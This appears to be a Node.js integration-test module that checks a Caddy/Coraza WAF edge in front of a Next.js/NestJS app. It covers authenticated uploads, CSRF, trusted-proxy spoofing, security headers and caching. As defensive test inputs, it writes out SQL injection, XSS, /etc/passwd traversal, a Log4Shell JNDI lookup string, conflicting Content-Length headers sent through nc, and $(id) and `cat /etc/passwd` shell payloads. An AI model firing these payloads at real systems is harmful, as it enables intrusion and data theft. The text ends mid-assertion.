import assert from 'node:assert/strict';
import { createHash, createHmac, randomBytes, randomUUID } from 'node:crypto';
import { mkdirSync, readFileSync, writeFileSync } from 'node:fs';
import { createRequire } from 'node:module';
import { resolve } from 'node:path';
import { spawnSync } from 'node:child_process';
import {
  edgeContainer,
  edgeImage,
  edgeImageId,
  edgePorts,
  webPort,
  apiPort,
} from './edge-lifecycle.mjs';

/**
 * Integrated edge checks: the pinned Caddy/Coraza/CRS build in front of the
 * **real** Caddy → Next.js → NestJS path.
 *
 * `scripts/check-edge.mjs` owns the stack and calls this module, so it can be
 * run under the machine-wide test lock alongside the integration and browser
 * suites. Nothing here is skipped silently: if the intended origin does not
 * answer with the application's own health payload, the run fails.
 *
 * What a pass proves: the WAF is in the path, legitimate pages/auth/CSRF and a
 * full 20 MiB + framing multipart upload traverse it as an authenticated
 * session, controlled attacks are refused, the trusted-proxy boundary rejects
 * spoofing (proved from the throttle ledger the API actually wrote), security
 * headers are singular and consistent, and private responses stay `no-store`.
 *
 * What a pass does **not** prove: public certificate issuance, a real host,
 * external IPv4/IPv6 exposure, or PDF parsing/scanner acceptance.
 */
const apiRequire = createRequire(resolve('apps/api/package.json'));
const { Pool } = apiRequire('pg');

const directory = resolve('.local/edge-integrated');
mkdirSync(directory, { recursive: true });

export const origin =
  process.env.AEGIS_EDGE_ORIGIN ?? `http://127.0.0.1:${edgePorts.origin}`;
export const tlsOrigin =
  process.env.AEGIS_EDGE_TLS_ORIGIN ?? `https://localhost:${edgePorts.tls}`;
export const redirectOrigin =
  process.env.AEGIS_EDGE_REDIRECT_ORIGIN ??
  `http://127.0.0.1:${edgePorts.redirect}`;
export const webOrigin =
  process.env.AEGIS_WEB_ORIGIN ?? `http://127.0.0.1:${webPort}`;
export const apiOrigin = `http://127.0.0.1:${apiPort}`;

/** Multipart framing overhead budget documented by #13. */
export const multipartFramingBudget = 1024 * 1024;
/** Whole-request ceiling shared by the proxy, the parser and the edge. */
export const multipartRequestCeiling = 21 * 1024 * 1024;
/** Per-file maximum. */
export const maxPdfBytes = 20 * 1024 * 1024;

/**
 * A PDF-shaped body of an exact byte length.
 *
 * The header/trailer shape is what the application's structural check reads and
 * what the WAF inspects. Real format acceptance and scanning are #13's, and are
 * not claimed here.
 */
export function pdfOfSize(bytes, marker) {
  const header = Buffer.from(`%PDF-1.7\n% ${marker}\n`);
  const footer = Buffer.from(
    '\ntrailer\n<< /Root 1 0 R >>\nstartxref\n0\n%%EOF\n',
  );
  if (bytes < header.byteLength + footer.byteLength)
    throw new Error('synthetic payload too small');
  return Buffer.concat([
    header,
    Buffer.alloc(bytes - header.byteLength - footer.byteLength, 0x20),
    footer,
  ]);
}

const payloadPaths = {};
for (const [name, size, marker] of [
  ['small.pdf', 2048, 'small synthetic upload'],
  ['at-limit.pdf', maxPdfBytes, 'maximum-size synthetic upload'],
  [
    'limit-plus-one.pdf',
    maxPdfBytes + 1,
    'one byte past the synthetic file bound',
  ],
  [
    'over-envelope.pdf',
    multipartRequestCeiling + 4096,
    'beyond the synthetic request envelope',
  ],
]) {
  const path = resolve(directory, name);
  writeFileSync(path, pdfOfSize(size, marker));
  payloadPaths[name] = path;
}
export { payloadPaths };

function curl(args, { timeout = 180 } = {}) {
  const result = spawnSync(
    'curl',
    [
      '--silent',
      '--show-error',
      // Probe URLs deliberately contain bracketed framework asset names such as
      // `[turbopack]`; without this, curl treats them as a URL glob and fails
      // with "bad range" before the request is even sent.
      '--globoff',
      '--connect-timeout',
      '5',
      '--max-time',
      String(timeout),
      ...args,
    ],
    { encoding: 'utf8', maxBuffer: 32 * 1024 * 1024 },
  );
  if (result.error) throw result.error;
  return result.stdout;
}

function run(command, args) {
  const result = spawnSync(command, args, {
    encoding: 'utf8',
    maxBuffer: 32 * 1024 * 1024,
    timeout: 180000,
  });
  if (result.status !== 0)
    throw new Error(
      `${command} ${args.join(' ')} failed (status ${result.status}, signal ${result.signal}, error ${result.error?.message}): ${result.stderr || result.stdout}`,
    );
  return result.stdout;
}

/** HTTP status for a request, without following redirects. */
export function status(args, options) {
  const output = curl(
    ['-o', '/dev/null', '-w', '%{http_code}', ...args],
    options,
  );
  return Number(output.trim().split(/\s+/).pop());
}

/** Response headers (including every repeat of a repeated header). */
export function headers(args, options) {
  return curl(['-D', '-', '-o', '/dev/null', ...args], options);
}

/** Every value of a header, preserving duplicates. */
export function values(raw, name) {
  return raw
    .split(/\r?\n/)
    .filter((line) => line.toLowerCase().startsWith(`${name.toLowerCase()}:`))
    .map((line) => line.slice(line.indexOf(':') + 1).trim());
}

/**
 * HTTP status plus the body for a request, so a check can assert the
 * application's own payload rather than only the code.
 */
export function response(args, options) {
  const output = curl(['-w', '\n%{http_code}', ...args], options);
  const boundary = output.lastIndexOf('\n');
  return {
    body: output.slice(0, boundary),
    status: Number(output.slice(boundary + 1).trim()),
  };
}

const observations = [];
export function observe(suite, name, expected, actual) {
  observations.push({ suite, name, expected, actual });
  assert.equal(
    actual,
    expected,
    `${suite}:${name} — expected ${expected}, observed ${actual}`,
  );
}
export function observationsSoFar() {
  return [...observations];
}

/**
 * Refuse to run unless the intended origin is the real application.
 *
 * A synthetic responder, a bare Next page or a stale container would all answer
 * *something*; only the application's own readiness payload proves the chain
 * reached Nest through Next and the edge.
 */
export async function requireApplication() {
  let answer;
  try {
    answer = await fetch(`${origin}/api/health/live`, {
      signal: AbortSignal.timeout(8000),
    });
  } catch (error) {
    throw new Error(
      `The intended origin ${origin} did not answer. Run this suite through \`pnpm check:edge\`, which starts the real stack under the shared test lock. ${String(error)}`,
    );
  }
  assert.equal(
    answer.status,
    200,
    `The intended origin ${origin} answered ${answer.status}; it must serve /api/health/live.`,
  );
  const body = await answer.json();
  assert.equal(
    body.status,
    'ok',
    'The origin must be the real application, not a synthetic responder.',
  );
  return body;
}

/**
 * Prove the intended origin is the only published browser-facing port, and
 * that the application listeners are loopback-bound.
 *
 * This is a local boundary check, not an external-exposure claim: it reads the
 * bindings this run created, which is exactly what a local fixture can prove.
 * External IPv4/IPv6 behaviour needs an authorized host.
 */
export function directBypassFindings() {
  const portStates = [];
  for (const [name, port] of [
    ['edge', edgePorts.origin],
    ['next', webPort],
    ['api', apiPort],
  ]) {
    const bound = run('bash', [
      '-c',
      `(lsof -nP -iTCP:${port} -sTCP:LISTEN 2>/dev/null || true) | awk 'NR>1 {print $9}' | sort -u`,
    ])
      .trim()
      .split('\n')
      .filter(Boolean);
    portStates.push({ name, port, bound });
  }
  return portStates;
}

/**
 * The peer address the edge container measures for host traffic.
 *
 * The edge is a container with `host.docker.internal` reachability, so a
 * request that arrives from the host appears to come from the Docker bridge
 * gateway rather than from `127.0.0.1`. Read from the running container so the
 * check does not hard-code a subnet Docker may assign differently. Lazy because
 * the container does not exist until the runner has started it.
 */
let cachedPeerAddress;
export function edgePeerAddress() {
  if (cachedPeerAddress !== undefined) return cachedPeerAddress;
  cachedPeerAddress =
    process.env.AEGIS_EDGE_PEER_ADDRESS ??
    (
      spawnSync(
        'docker',
        [
          'exec',
          edgeContainer,
          'sh',
          '-c',
          "ip route | awk '/default/ {print $3}'",
        ],
        { encoding: 'utf8', timeout: 15000 },
      ).stdout ?? ''
    ).trim();
  return cachedPeerAddress;
}

/** The throttle bucket the API writes for one limiter and one subject. */
function bucketOf(action, subject) {
  return createHash('sha256').update(`${action}:${subject}`).digest('hex');
}

/** Minimal RFC 6238 code so the check owns its own authenticator. */
function authenticatorCode(secret) {
  const alphabet = 'ABCDEFGHIJKLMNOPQRSTUVWXYZ234567';
  const bits = [...secret]
    .map((character) =>
      alphabet.indexOf(character).toString(2).padStart(5, '0'),
    )
    .join('');
  const bytes = Buffer.from(
    (bits.match(/.{8}/g) ?? []).map((byte) => parseInt(byte, 2)),
  );
  const counter = Buffer.alloc(8);
  counter.writeBigUInt64BE(BigInt(Math.floor(Date.now() / 30000) - 1));
  const digest = createHmac('sha1', bytes).update(counter).digest();
  const offset = digest[digest.length - 1] & 15;
  return String((digest.readUInt32BE(offset) & 0x7fffffff) % 1000000).padStart(
    6,
    '0',
  );
}

/**
 * A real authenticated actor, created exactly the way the browser suites create
 * one: synthetic rows, a single-use invitation token, activation, TOTP
 * enrolment and verification. Only then can the upload assertions mean
 * anything, because an unauthenticated POST would be refused by the MFA guard
 * before the body mattered.
 */
async function authenticatedActor(pool, label) {
  const password = `${label} river lantern cotton orbit 472!`;
  const userId = randomUUID();
  const personId = randomUUID();
  const token = randomBytes(32).toString('base64url');
  await pool.query('INSERT INTO person (id,display_name) VALUES ($1,$2)', [
    personId,
    `Synthetic edge ${label}`,
  ]);
  await pool.query(
    "INSERT INTO user_account (id,person_id,email_canonical,status) VALUES ($1,$2,$3,'INVITED')",
    [userId, personId, `edge-${label}-${userId}@example.invalid`],
  );
  await pool.query(
    "INSERT INTO action_token(id,user_id,purpose,token_hash,expires_at) VALUES ($1,$2,'INVITATION',$3,clock_timestamp()+interval '10 minutes')",
    [randomUUID(), userId, createHash('sha256').update(token).digest('hex')],
  );

  const jar = resolve(directory, `actor-${label}-${randomUUID()}.txt`);
  // Read *and* write the cookie jar: the CSRF secret lives in the session the
  // first response sets, so a jar that is only written would mint a new
  // anonymous session per call and every token would be foreign to the next
  // request.
  const csrf = async () => {
    const answer = response(['-b', jar, '-c', jar, `${origin}/api/auth/csrf`]);
    assert.equal(answer.status, 200, 'csrf token must be issueable');
    return JSON.parse(answer.body).csrfToken;
  };
  const post = async (path, body) =>
    response([
      '-b',
      jar,
      '-c',
      jar,
      '-H',
      `Origin: ${origin}`,
      '-H',
      `X-CSRF-Token: ${await csrf()}`,
      '-H',
      'Content-Type: application/json',
      '--data',
      JSON.stringify(body),
      `${origin}${path}`,
    ]);

  const activation = await post('/api/activation', { token, password });
  assert.equal(activation.status, 201, 'activation must traverse the edge');
  const enrollment = await post('/api/auth/enrollment', {});
  assert.equal(enrollment.status, 201, 'TOTP enrolment must traverse the edge');
  const factor = await post('/api/auth/factor', {
    code: authenticatorCode(JSON.parse(enrollment.body).secret),
    method: 'totp',
  });
  assert.equal(factor.status, 201, 'TOTP verification must traverse the edge');

  const organization = randomUUID();
  const offering = randomUUID();
  // The upload authorization reads permission_relationship for enrolment plus
  // an explicit grant; the academic catalog itself is deliberately not seeded,
  // so this fixture proves the upload path and nothing more.
  await pool.query(
    'INSERT INTO permission_organization(id,label) VALUES ($1,$2)',
    [organization, 'Synthetic edge organization'],
  );
  await pool.query(
    'INSERT INTO permission_offering(id,org_unit_id) VALUES ($1,$2)',
    [offering, organization],
  );
  await pool.query(
    `INSERT INTO permission_relationship(id,person_id,offering_id,kind,valid_from)
     VALUES ($1,$2,$3,'ENROLLMENT',clock_timestamp()-interval '1 minute')`,
    [randomUUID(), personId, offering],
  );
  await pool.query(
    'INSERT INTO role(id,code) VALUES ($1,$2) ON CONFLICT (code) DO NOTHING',
    [randomUUID(), 'student'],
  );
  const assignment = randomUUID();
  await pool.query(
    `INSERT INTO role_assignment(id,user_id,role_id,scope_type,offering_id,valid_from)
     VALUES ($1,$2,(SELECT id FROM role WHERE code='student'),'OFFERING',$3,clock_timestamp()-interval '1 minute')`,
    [assignment, userId, offering],
  );
  // Submission-attempt actions all project to the one `attempt` resource kind
  // (see `attemptResourceKind`), so this fixture grants exactly what the
  // intake predicate reads instead of the older `private_file` kind.
  for (const action of ['attempt.upload', 'submission.download'])
    await pool.query(
      'INSERT INTO permission_grant(id,assignment_id,action,resource_kind) VALUES ($1,$2,$3,$4)',
      [randomUUID(), assignment, action, 'attempt'],
    );

  return { userId, personId, offering, jar, csrf, post, password };
}

export async function runIntegratedChecks({ token }) {
  await requireApplication();

  const pool = new Pool({
    connectionString: process.env.MIGRATION_DATABASE_URL,
  });
  try {
    // The browser-facing origin shares one loopback address with the throttle
    // ledger, so a previous run's exhausted bucket must not be mistaken for a
    // product failure. This clears a synthetic rate-limit ledger only.
    await pool.query('DELETE FROM identity_attempt');
    const actor = await authenticatedActor(pool, 'uploader');

    // ---------------------------------------------------------------------
    // Legitimate traffic through the edge.
    // ---------------------------------------------------------------------
    observe('legitimate', 'page', 200, status([`${origin}/`]));
    observe('legitimate', 'health', 200, status([`${origin}/api/health/live`]));
    observe(
      'legitimate',
      'csrf-token',
      200,
      status([`${origin}/api/auth/csrf`]),
    );
    // The health payload proves the origin is the real application and not a
    // synthetic responder sitting in front of the WAF.
    observe(
      'legitimate',
      'health-is-application',
      'ok',
      response([`${origin}/api/health/live`]).body.includes('"status":"ok"')
        ? 'ok'
        : 'not-the-application',
    );

    // A session-bound CSRF POST must be accepted through the edge: the proxy
    // relays the cookie, Origin and X-CSRF-Token, and Nest verifies the token
    // against the session the cookie identifies.
    const echoToken = await actor.csrf();
    observe(
      'legitimate',
      'csrf-post-with-origin',
      201,
      status([
        '-b',
        actor.jar,
        '-H',
        `Origin: ${origin}`,
        '-H',
        `X-CSRF-Token: ${echoToken}`,
        '-H',
        'Content-Type: application/json',
        '--data',
        '{}',
        `${origin}/api/local-probe/echo`,
      ]),
    );

    // The same POST without the CSRF header must be refused: the edge must not
    // reintroduce a token or strip the check.
    observe(
      'legitimate',
      'csrf-post-without-token-refused',
      403,
      status([
        '-b',
        actor.jar,
        '-H',
        `Origin: ${origin}`,
        '-H',
        'Content-Type: application/json',
        '--data',
        '{}',
        `${origin}/api/local-probe/echo`,
      ]),
    );

    // A wrong Origin must be refused even though the WAF allowed the request.
    observe(
      'legitimate',
      'csrf-post-wrong-origin-refused',
      403,
      status([
        '-b',
        actor.jar,
        '-H',
        'Origin: http://attacker.invalid',
        '-H',
        `X-CSRF-Token: ${echoToken}`,
        '-H',
        'Content-Type: application/json',
        '--data',
        '{}',
        `${origin}/api/local-probe/echo`,
      ]),
    );

    // Set-Cookie must survive the edge with its attributes intact. A dedicated
    // jar is used so the check cannot disturb the authenticated session (a
    // cookie jar written without being read would replace it with a fresh
    // anonymous one).
    const relayJar = resolve(directory, `relay-${randomUUID()}.txt`);
    const sessionHeaders = headers(['-c', relayJar, `${origin}/api/auth/csrf`]);
    const forwardedCookies = values(sessionHeaders, 'set-cookie');
    assert.ok(
      forwardedCookies.length >= 1,
      'The edge must relay Set-Cookie from the session store',
    );
    for (const cookie of forwardedCookies) {
      assert.match(
        cookie.toLowerCase(),
        /httponly/,
        `Relayed cookie must stay HttpOnly: ${cookie}`,
      );
      assert.match(
        cookie.toLowerCase(),
        /samesite=lax/,
        `Relayed cookie must stay SameSite=Lax: ${cookie}`,
      );
      assert.match(
        cookie.toLowerCase(),
        /path=\//,
        `Relayed cookie must keep Path=/: ${cookie}`,
      );
      assert.doesNotMatch(
        cookie.toLowerCase(),
        /domain=/,
        `Relayed cookie must not gain a Domain attribute: ${cookie}`,
      );
    }

    // ---------------------------------------------------------------------
    // Attack probes.
    // ---------------------------------------------------------------------
    observe(
      'attack',
      'sql-injection-query',
      403,
      status([
        '--get',
        '--data-urlencode',
        "search=1' OR '1'='1' --",
        `${origin}/api/catalog`,
      ]),
    );
    observe(
      'attack',
      'xss-query',
      403,
      status([
        '--get',
        '--data-urlencode',
        'search=<script>alert(1)</script>',
        `${origin}/api/catalog`,
      ]),
    );
    observe(
      'attack',
      'xss-json-body',
      403,
      status([
        '-H',
        'Content-Type: application/json',
        '--data',
        '{"title":"<script>alert(1)</script>"}',
        `${origin}/api/announcements`,
      ]),
    );
    observe(
      'attack',
      'xss-multipart-field',
      403,
      status([
        '-H',
        'Expect:',
        '--form-string',
        'title=<script>alert(1)</script>',
        '-F',
        `file=@${payloadPaths['small.pdf']};type=application/pdf`,
        `${origin}/api/private-files`,
      ]),
    );
    observe(
      'attack',
      'path-traversal-query',
      403,
      status([
        '--get',
        '--data-urlencode',
        'file=../../../../etc/passwd',
        `${origin}/api/catalog`,
      ]),
    );
    observe(
      'attack',
      'log4shell-header',
      403,
      status([
        '-H',
        'X-Api-Version: ${jndi:ldap://203.0.113.9/a}',
        `${origin}/api/catalog`,
      ]),
    );

    // Oversized body: refused by the edge with a clean 413, not a truncated
    // inspection and not a 500.
    observe(
      'attack',
      'oversized-body',
      413,
      status([
        '-H',
        'Expect:',
        '-F',
        `file=@${payloadPaths['over-envelope.pdf']};type=application/pdf`,
        `${origin}/api/private-files`,
      ]),
    );

    // Protocol violation: a contradictory Content-Length is rejected at the
    // protocol layer before the WAF or the application see it.
    const smuggling = run('bash', [
      '-c',
      `printf 'GET /api/health/live HTTP/1.1\\r\\nHost: 127.0.0.1\\r\\nContent-Length: 5\\r\\nContent-Length: 6\\r\\nConnection: close\\r\\n\\r\\nhello' | nc -w 5 127.0.0.1 ${edgePorts.origin} | head -1 | awk '{print $2}'`,
    ]).trim();
    observe('attack', 'protocol-double-content-length', '400', smuggling);

    // ---------------------------------------------------------------------
    // Legitimate uploads at the documented bounds, as a real session.
    // ---------------------------------------------------------------------
    const upload = async (file, extra = []) => {
      const answer = response([
        '-b',
        actor.jar,
        '-H',
        `Origin: ${origin}`,
        '-H',
        `X-CSRF-Token: ${await actor.csrf()}`,
        '-H',
        'Expect:',
        '-F',
        `offeringId=${actor.offering}`,
        ...extra,
        '-F',
        `file=@${payloadPaths[file]};type=application/pdf`,
        `${origin}/api/private-files`,
      ]);
      if (answer.status !== 201 && answer.status !== 413)
        throw new Error(
          `upload ${file} answered ${answer.status}: ${answer.body.slice(0, 400)}`,
        );
      return answer.status;
    };

    observe('upload', 'small-multipart', 201, await upload('small.pdf'));
    // The full documented maximum: exactly 20 MiB of file plus real multipart
    // framing must traverse the edge and be accepted by the application.
    observe(
      'upload',
      'twenty-mebibytes-at-file-limit',
      201,
      await upload('at-limit.pdf', ['-F', 'filename=maximum-size.pdf']),
    );

    // Measure the real request size so the envelope claim is arithmetic rather
    // than an assumption: the whole request must stay under the 21 MiB ceiling
    // while the file alone is exactly 20 MiB.
    const measured = Number(
      curl([
        '-b',
        actor.jar,
        '-H',
        `Origin: ${origin}`,
        '-H',
        `X-CSRF-Token: ${await actor.csrf()}`,
        '-H',
        'Expect:',
        '-F',
        `offeringId=${actor.offering}`,
        '-F',
        'filename=measured.pdf',
        '-F',
        `file=@${payloadPaths['at-limit.pdf']};type=application/pdf`,
        '-o',
        '/dev/null',
        '-w',
        '%{size_upload}',
        `${origin}/api/private-files`,
      ]).trim(),
    );
    assert.ok(
      measured > maxPdfBytes,
      'A multipart request must be larger than its file alone (framing overhead)',
    );
    assert.ok(
      measured <= multipartRequestCeiling,
      `The maximum legitimate upload must fit the ${multipartRequestCeiling}-byte envelope; measured ${measured}`,
    );
    const overhead = measured - maxPdfBytes;
    assert.ok(
      overhead <= multipartFramingBudget,
      `Framing overhead ${overhead} must fit the documented ${multipartFramingBudget}-byte budget`,
    );

    // #13's application-side file cap still holds: one byte past the file bound
    // is refused by the parser even though the edge would have carried it.
    observe(
      'upload',
      'one-byte-past-file-limit',
      413,
      await upload('limit-plus-one.pdf', [
        '-F',
        'filename=one-byte-too-many.pdf',
      ]),
    );

    // `Expect: 100-continue` is recorded, not hidden. CRS rule 920450 restricts
    // the header with critical severity, so the request is blocked before the
    // body is sent. Browsers do not send `Expect` for fetch/XHR/form uploads.
    observe(
      'upload',
      'expect-100-continue-blocked-as-recorded',
      403,
      status([
        '-H',
        'Expect: 100-continue',
        '-H',
        'Content-Type: application/json',
        '--data',
        '{"title":"Synthetic assignment"}',
        `${origin}/api/announcements`,
      ]),
    );

    // ---------------------------------------------------------------------
    // Trusted proxy: client spoofing must fail.
    // ---------------------------------------------------------------------
    //
    // The readable proof is the throttle ledger the API itself wrote: every
    // limiter bucket is keyed on the *resolved* client address. `POST
    // /api/auth/password` writes one such bucket before it can decide anything
    // about the credential, so whatever address ends up in `identity_attempt`
    // is the address the API actually believed.
    const forged = '203.0.113.9';
    const spoof = [
      '-H',
      `X-Forwarded-For: ${forged}`,
      '-H',
      `X-Real-IP: ${forged}`,
      '-H',
      `Forwarded: for=${forged}`,
      '-H',
      `X-Aegis-Client-Address: ${forged}`,
    ];
    const passwordAttempt = async (target, extra) =>
      status([
        '-b',
        actor.jar,
        '-H',
        `Origin: ${origin}`,
        '-H',
        `X-CSRF-Token: ${await actor.csrf()}`,
        '-H',
        'Content-Type: application/json',
        '--data',
        '{"email":"nobody@example.invalid","password":"synthetic-wrong-password"}',
        ...extra,
        `${target}/api/auth/password`,
      ]);

    // The address buckets are every bucket in the ledger except the per-account
    // one, which is keyed on the submitted e-mail rather than on a client
    // address. Deriving them this way keeps the check honest without depending
    // on the container being readable at that instant (a container exec can
    // fail transiently and would otherwise look like a trust failure).
    const bucketsFor = async (action) => {
      const rows = await pool.query('SELECT bucket FROM identity_attempt');
      const all = rows.rows.map((row) => row.bucket);
      const accountBuckets = new Set(
        ['nobody@example.invalid'].map((email) =>
          bucketOf('password-account', email),
        ),
      );
      return {
        all,
        address: all.filter((bucket) => !accountBuckets.has(bucket)),
        has: (address) => all.includes(bucketOf(action, address)),
      };
    };
    const resetLedger = () => pool.query('DELETE FROM identity_attempt');

    // 1. Straight at the API with every forwarded header a client can invent.
    await resetLedger();
    observe(
      'proxy',
      'direct-to-api-with-forged-headers-refused-normally',
      403,
      await passwordAttempt(apiOrigin, spoof),
    );
    const directBuckets = await bucketsFor('password-address');
    assert.ok(
      !directBuckets.has(forged),
      'A header sent straight to the API must never become the client address',
    );
    assert.ok(
      directBuckets.has('127.0.0.1'),
      'The measured TCP peer must be the address the throttle ledger records',
    );

    // 2. Through the edge with the same forgery. Caddy rewrites the attestation
    // from the connection it measured. Because the edge runs in a container,
    // the peer it measures for host traffic is the Docker bridge gateway, not
    // loopback — which is fine and is recorded as evidence: the point is that
    // the recorded address is the measured peer and never the client's claim.
    await resetLedger();
    observe(
      'proxy',
      'through-edge-with-forged-headers-refused-normally',
      403,
      await passwordAttempt(origin, spoof),
    );
    const edgeBuckets = await bucketsFor('password-address');
    assert.ok(
      !edgeBuckets.has(forged),
      'The edge must replace, not relay, a client-supplied forwarded address',
    );
    assert.equal(
      edgeBuckets.address.length,
      1,
      `The edge must attest exactly one measured peer; got ${JSON.stringify(edgeBuckets.address)}`,
    );
    observations.push({
      suite: 'proxy',
      name: 'edge-attests-the-measured-peer',
      expected: 'one measured peer address, never the forged one',
      actual: `container-visible peer ${edgePeerAddress() || 'unreadable'}`,
    });

    // 3. Straight at Next: it is not a trust boundary. Without the deployment
    // secret the pair is dropped and the forged address never reaches Nest.
    await resetLedger();
    observe(
      'proxy',
      'next-without-token-drops-attestation',
      403,
      await passwordAttempt(webOrigin, spoof),
    );
    const nextBuckets = await bucketsFor('password-address');
    assert.ok(
      !nextBuckets.has(forged),
      'Next must drop an attestation presented without the edge token',
    );
    assert.ok(
      nextBuckets.has('127.0.0.1'),
      'Without an attestation Next must fall through to the measured peer',
    );
    // And a *wrong* token must behave exactly like no token at all.
    await resetLedger();
    observe(
      'proxy',
      'next-with-wrong-token-drops-attestation',
      403,
      await passwordAttempt(webOrigin, [
        ...spoof,
        '-H',
        'X-Aegis-Edge-Token: definitely-not-the-edge-token',
      ]),
    );
    const wrongTokenBuckets = await bucketsFor('password-address');
    assert.ok(
      !wrongTokenBuckets.has(forged),
      'A wrong edge token must not be able to assert a client address',
    );

    // 4. The control for all of the above: the same forgery *with* the real
    // deployment secret is believed. This is recorded deliberately — on this
    // machine Next and any local process share 127.0.0.1, so the secret, not the
    // address, is the boundary. A process able to read `.env` is already inside
    // the deployment; what these checks prove is that a process that merely
    // claims an address cannot cross it.
    await resetLedger();
    await passwordAttempt(webOrigin, [
      ...spoof,
      '-H',
      `X-Aegis-Edge-Token: ${token}`,
    ]);
    const attestedBuckets = await bucketsFor('password-address');
    assert.ok(
      attestedBuckets.has(forged),
      'With the real edge token the attestation must be honoured — otherwise the token is not load-bearing',
    );
    observations.push({
      suite: 'proxy',
      name: 'real-edge-token-is-what-is-load-bearing',
      expected: 'forged address honoured only with the deployment secret',
      actual: 'honoured',
    });
    // Leave the ledger clean for the assertions that follow and for a rerun.
    await resetLedger();

    // A direct request to Next must also still serve normally: dropping the
    // attestation is a downgrade of trust, never a denial of service.
    observe(
      'proxy',
      'next-with-wrong-edge-token-still-serves',
      200,
      status([
        '-H',
        `X-Aegis-Client-Address: ${forged}`,
        '-H',
        'X-Aegis-Edge-Token: definitely-not-the-token',
        `${webOrigin}/api/health/live`,
      ]),
    );

    // ---------------------------------------------------------------------
    // Security headers: singular and consistent, no duplicates.
    // ---------------------------------------------------------------------
    const page = headers([`${origin}/`]);
    const pageCsp = values(page, 'content-security-policy');
    assert.equal(
      pageCsp.length,
      1,
      `A document must carry exactly one CSP; got ${JSON.stringify(pageCsp)}`,
    );
    assert.match(pageCsp[0], /default-src 'self'/);
    assert.match(pageCsp[0], /frame-ancestors 'none'/);
    assert.match(pageCsp[0], /object-src 'none'/);
    assert.match(pageCsp[0], /base-uri/);
    assert.match(pageCsp[0], /'nonce-[A-Za-z0-9+/=]+'/);
    assert.match(pageCsp[0], /'strict-dynamic'/);
    assert.doesNotMatch(
      pageCsp[0],
      /script-src[^;]*unsafe-inline/,
      'script-src must not allow inline script',
    );
    assert.equal(values(page, 'x-content-type-options').length, 1);
    assert.equal(values(page, 'x-content-type-options')[0], 'nosniff');
    assert.equal(values(page, 'x-frame-options')[0], 'DENY');
    assert.equal(values(page, 'referrer-policy')[0], 'no-referrer');
    assert.equal(
      values(page, 'strict-transport-security').length,
      0,
      'HSTS must not be emitted over plain HTTP',
    );
    assert.equal(
      values(page, 'x-powered-by').length,
      0,
      'No framework banner may be exposed',
    );
    assert.equal(
      values(page, 'server').length,
      0,
      'The edge must strip the Server banner',
    );

    // The WAF's own rejection must also carry the header set: a 403 with no
    // headers would be a control that leaks a distinguishing fingerprint.
    const blocked = headers([
      '--get',
      '--data-urlencode',
      "search=1' OR '1'='1' --",
      `${origin}/api/catalog`,
    ]);
    assert.equal(values(blocked, 'x-content-type-options')[0], 'nosniff');
    assert.equal(values(blocked, 'x-frame-options')[0], 'DENY');
    assert.equal(values(blocked, 'content-security-policy').length, 1);

    // An API/attachment response must not acquire a second, conflicting policy.
    const apiHeaders = headers([`${origin}/api/health/live`]);
    assert.ok(
      values(apiHeaders, 'content-security-policy').length <= 1,
      'No duplicate CSP on an API response',
    );

    // ---------------------------------------------------------------------
    // Every asset the document itself asks for must be served.
    //
    // This is the regression that a header-only check cannot see: the browser
    // suite once failed every UI interaction while every API assertion passed,
    // because CRS rule 932130 matched the brackets in Next's Turbopack dev
    // chunk name `[turbopack]_…js` and answered a legitimate script with a WAF
    // 403. React then never hydrated. Fetching the real `src`s out of the
    // rendered document proves the page can actually run, not merely render.
    // ---------------------------------------------------------------------
    const document = response([`${origin}/`]).body;
    const scripts = [...document.matchAll(/<script[^>]+src="([^"]+)"/g)].map(
      (match) => match[1],
    );
    assert.ok(
      scripts.length > 0,
      'The document must reference its own scripts',
    );
    const refused = scripts.filter(
      (script) => status([`${origin}${script}`]) !== 200,
    );
    observe(
      'assets',
      'every-document-script-is-served',
      'none refused',
      refused.length === 0 ? 'none refused' : `refused ${refused.join(', ')}`,
    );

    // The same relaxation must not become a bypass. These sit next to the
    // allowed name and must still be refused by the rule that was tuned.
    observe(
      'assets',
      'shell-expression-in-static-path-refused',
      403,
      status([`${origin}/_next/static/$(id).js`]),
    );
    observe(
      'assets',
      'shell-expression-inside-chunk-name-refused',
      403,
      status([`${origin}/_next/static/chunks/[turbopack].$(id).js`]),
    );
    observe(
      'assets',
      'traversal-under-static-prefix-refused',
      403,
      status([`${origin}/_next/static/..%2f..%2f..%2fetc%2fpasswd`]),
    );
    // The tune is scoped to REQUEST_FILENAME. An argument payload on an
    // otherwise-allowed chunk path must still be caught through the ARGS
    // target of the same rule.
    observe(
      'assets',
      'argument-payload-on-chunk-path-refused',
      403,
      status([
        `${origin}/_next/static/chunks/app_1.js?q=%60cat%20/etc/passwd%60`,
      ]),
    );

    // Tune 9001 is only correct if it stays narrow: it removes rule 920350 for
    // a *loopback* Host and for nothing else. A non-loopback numeric Host must
    // still accumulate its anomaly score (visible as a Coraza warning), even
    // when that score alone is below the blocking threshold.
    const hostileHostWarning = run('bash', [
      '-c',
      `curl -s -o /dev/null -H 'Host: 203.0.113.7' '${origin}/'; sleep 1; docker logs --since 10s ${edgeContainer} 2>&1 | grep -c '920350' || true`,
    ]).trim();
    assert.ok(
      Number(hostileHostWarning) >= 1,
      'Rule 920350 must still fire for a non-loopback numeric Host; tune 9001 must be loopback-only',
    );
    observations.push({
      suite: 'assets',
      name: 'numeric-host-tune-is-loopback-only',
      expected: '920350 still fires for a non-loopback numeric Host',
      actual: `fired ${hostileHostWarning}x`,
    });

    // ---------------------------------------------------------------------
    // Private responses stay no-store and are not shared across users.
    // ---------------------------------------------------------------------
    const privateHeaders = headers([`${origin}/api/auth/session`]);
    assert.match(
      values(privateHeaders, 'cache-control')[0] ?? '',
      /no-store/,
      'A private API response must be no-store through the edge',
    );
    // `Vary` is additive: Next appends its own router-state variants, and the
    // proxy adds `Cookie, Origin`. Several Vary lines are legal; what matters is
    // that Cookie is named in the combined set.
    assert.match(
      values(privateHeaders, 'vary').join(', '),
      /(^|,\s*)Cookie(,|$)/i,
      `A private API response must vary on Cookie; got ${JSON.stringify(values(privateHeaders, 'vary'))}`,
    );

    // Two independent cookie jars must receive different sessions; a shared
    // cache or a session that ignored the Cookie header would collapse them.
    const firstJar = resolve(directory, `a-${randomUUID()}.txt`);
    const secondJar = resolve(directory, `b-${randomUUID()}.txt`);
    const csrfOf = (jar) =>
      JSON.parse(
        curl(['-b', jar, '-c', jar, '--fail', `${origin}/api/auth/csrf`]),
      ).csrfToken;
    const firstSession = csrfOf(firstJar);
    const secondSession = csrfOf(secondJar);
    assert.notEqual(
      firstSession,
      secondSession,
